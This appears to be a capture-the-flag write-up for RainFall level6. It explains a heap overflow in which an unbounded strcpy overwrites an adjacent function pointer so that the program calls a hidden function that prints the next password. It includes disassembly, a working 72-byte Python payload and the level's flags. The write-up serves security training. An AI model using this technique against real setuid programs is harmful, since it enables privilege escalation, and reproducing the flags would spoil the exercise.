# level6

| | |
| --- | --- |
| login | `level6` / `d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31` (level5's flag) |
| next pass (level7) | `f73dcb7a06f60e3ccc608990b0a046359d42a1a0489ffeefd0d9cb2d7c9cb82d` |

Setuid binary owned by level7. Bare it segfaults (reaches for `argv[1]`), so it wants an
argument. Give it one and it says `Nope`:

```bash
level6@RainFall:~$ ./level6 hello
Nope
```

No format string this time. The interesting part is what it does with the argument.

`main` makes two heap allocations then trusts `strcpy` (see `source`):

```
8048485:  mov DWORD PTR [esp],0x40 ; call malloc   -> buf  (64 bytes)
8048495:  mov DWORD PTR [esp],0x4  ; call malloc   -> fp   (4 bytes)
80484a5:  mov edx,0x8048468        ; m
80484ae:  mov [eax],edx            ; *fp = m
80484c5:  call strcpy              ; strcpy(buf, argv[1]), no bounds check
80484d0:  call eax                 ; (*fp)()
```

So two heap chunks: a 64-byte `buf`, and right after it a 4-byte slot `fp` holding a function
pointer, set to `m` (which just prints `Nope`). `strcpy` copies our argument into `buf` with no
length check, then the program calls whatever `fp` points at.

The two chunks are heap neighbours, so overflowing `buf` runs into `fp`. And there's a better
callback to aim at:

```
08048454 <n>:
 804845a:  mov DWORD PTR [esp],0x80485b0   ; "/bin/cat /home/user/level7/.pass"
 8048461:  call system
```

`n()` (`0x08048454`) cats the next password, and nothing calls it.

`buf` is 64 usable bytes; `fp` sits 72 bytes in (64 of buffer, then the 8-byte glibc chunk
header of the next allocation, then `fp`'s data). So: 72 bytes of filler, then `n`'s address over
the pointer:

```bash
level6@RainFall:~$ ./level6 "$(python -c 'print "A"*72 + "\x54\x84\x04\x08"')"
f73dcb7a06f60e3ccc608990b0a046359d42a1a0489ffeefd0d9cb2d7c9cb82d
```

`call eax` lands in `n()` instead of `m()` and cats level7's pass. `/tmp/l6_exploit.sh` is the
one-liner.
